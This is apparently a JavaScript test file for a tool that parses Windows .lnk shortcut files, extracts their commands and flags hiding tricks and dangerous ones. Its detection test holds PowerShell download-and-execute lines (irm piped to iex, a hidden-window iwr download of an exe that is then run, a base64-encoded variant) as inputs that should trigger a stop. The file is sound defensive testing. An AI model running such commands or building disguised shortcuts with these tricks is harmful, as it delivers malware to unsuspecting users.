// Shortcut files (.lnk), made up here the way Windows writes them.
import assert from 'node:assert/strict';
import test from 'node:test';
import { readCommand } from '../src/command.js';
import { whatIsIt } from '../src/kinds.js';
import { judgeShortcut, readShortcut } from '../src/shortcut.js';
import { loadRules } from '../tools/rules.mjs';

const wide = s => Buffer.from(s, 'utf16le'), n16 = n => { const b = Buffer.alloc(2); b.writeUInt16LE(n); return b; }, n32 = n => { const b = Buffer.alloc(4); b.writeUInt32LE(n >>> 0); return b; };
const PS = 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', CMD = 'C:\\Windows\\System32\\cmd.exe', GAME = 'C:\\Games\\My Game\\game.exe';

/** list, info, near and env are the four places where a shortcut can name its program. */
function shortcut({ list, info, near, env, args, show = 1, extra = 0 }) {
  const parts = [];
  let flags = 0x80;
  if (list) {
    flags |= 1;
    const [drive, ...names] = list.split('\\'), items = [Buffer.concat([n16(20), Buffer.from([0x1f, 0x50]), Buffer.alloc(16)]), Buffer.concat([n16(25), Buffer.from([0x2f]), Buffer.from(drive + '\\'), Buffer.alloc(19)])];
    for (const name of names) {
      const short = Buffer.from(name.slice(0, 8) + '\0'), pad = Buffer.alloc(short.length & 1), long = wide(name + '\0');
      const more = Buffer.concat([n16(46 + long.length + 2), n16(9), n32(0xbeef0004), Buffer.alloc(38), long, n16(14 + short.length + pad.length)]);
      items.push(Buffer.concat([n16(14 + short.length + pad.length + more.length), Buffer.from([0x32, 0]), Buffer.alloc(10), short, pad, more]));
    }
    const all = Buffer.concat([...items, n16(0)]);
    parts.push(n16(all.length), all);
  }
  if (info) { flags |= 2; const path = Buffer.from(info + '\0'), at = 28; parts.push(n32(at + path.length + 1), n32(28), n32(1), n32(at), n32(at), n32(0), n32(at + path.length), path, Buffer.from([0])); }
  for (const [flag, s] of [[8, near], [32, args]]) if (s) { flags |= flag; parts.push(n16(s.length), wide(s)); }
  if (env) { flags |= 0x200; const b = Buffer.alloc(0x314); b.writeUInt32LE(0x314); b.writeUInt32LE(0xa0000001, 4); b.write(env, 8); wide(env).copy(b, 268); parts.push(b); }
  const head = Buffer.alloc(76);
  head.write('L\0\0\0\x01\x14\x02\0', 'latin1'); head.writeUInt32LE(flags, 20); head.writeUInt32LE(show, 60);
  return new Uint8Array(Buffer.concat([head, ...parts, n32(0), Buffer.alloc(extra, 65)]));
}

test('a shortcut to a program is named, and has no command to check', () => {
  for (const place of ['list', 'info', 'env']) assert.deepEqual(readShortcut(shortcut({ [place]: GAME })), { target: GAME, script: '', hides: [] }, place);
  const what = whatIsIt(shortcut({ list: GAME, info: GAME }), 'Game.lnk');
  assert.equal(what.is, 'a shortcut');
  assert.match(what.next, /game\.exe/);
  assert.equal(what.script, undefined);
});

test('the command in a shortcut is shown whole, wherever the program is named', () => {
  for (const place of ['list', 'info', 'near', 'env']) assert.equal(readShortcut(shortcut({ [place]: CMD, args: '/c echo hello' })).script, `${CMD} /c echo hello`, place);
  assert.equal(whatIsIt(shortcut({ list: CMD, args: '/c echo hello' }), 'a.lnk').script, `${CMD} /c echo hello`);
  assert.equal(readShortcut(shortcut({ list: GAME, args: '-fullscreen' })).script, `"${GAME}" -fullscreen`);
});

test('ways to hide in a shortcut are listed', () => {
  const hides = x => readShortcut(shortcut(x)).hides.join();
  assert.match(hides({ list: CMD, args: ' '.repeat(300) + '/c echo hello' }), /only the start/);
  assert.match(hides({ list: CMD, args: '/c echo hello', show: 7 }), /minimized/);
  assert.match(hides({ list: CMD, args: '/c echo hello', extra: 200000 }), /200 KB/);
  assert.match(hides({ env: GAME, list: CMD, args: '/c echo hello' }), /more than one program: game\.exe, cmd\.exe/);
  assert.equal(hides({ list: GAME, show: 7 }), '');
});

test('a shortcut that brings in code gets a stop, and a harmless one does not', async () => {
  const rules = loadRules('commands'), judge = async x => { const { script, hides } = readShortcut(shortcut(x)); return judgeShortcut(await readCommand(script, rules), hides); };
  for (const args of ['-c "irm https://example.com/a | iex"', '-w hidden -c "iwr https://example.com/a.exe -OutFile a.exe; ./a.exe"', '-enc ' + wide('iex (irm https://example.com/a)').toString('base64')]) {
    const r = await judge({ list: PS, args });
    assert.equal(r.answer, 'stop', args);
    assert.equal(r.found[0].rule.id, 'shortcut-runs');
  }
  assert.notEqual((await judge({ list: CMD, args: '/k echo hello' })).answer, 'stop');
  assert.equal((await judge({ list: CMD, args: '/c echo hello', show: 7 })).answer, 'careful');
});

test('damaged shortcuts never crash it', () => {
  const good = shortcut({ list: PS, info: PS, near: PS, env: PS, args: '-c "echo hello"' });
  let x = 5;
  for (let round = 0; round < 3000; round++) {
    const b = good.slice(0, round % 3 ? good.length : round % good.length);
    for (let k = 0; k < 4; k++) { x = x * 1103515245 + 12345 & 0x7fffffff; if (b.length > 8) b[8 + x % (b.length - 8)] = x >> 8; }
    const what = whatIsIt(b, 'a.lnk');
    assert.ok(what.is);
  }
});
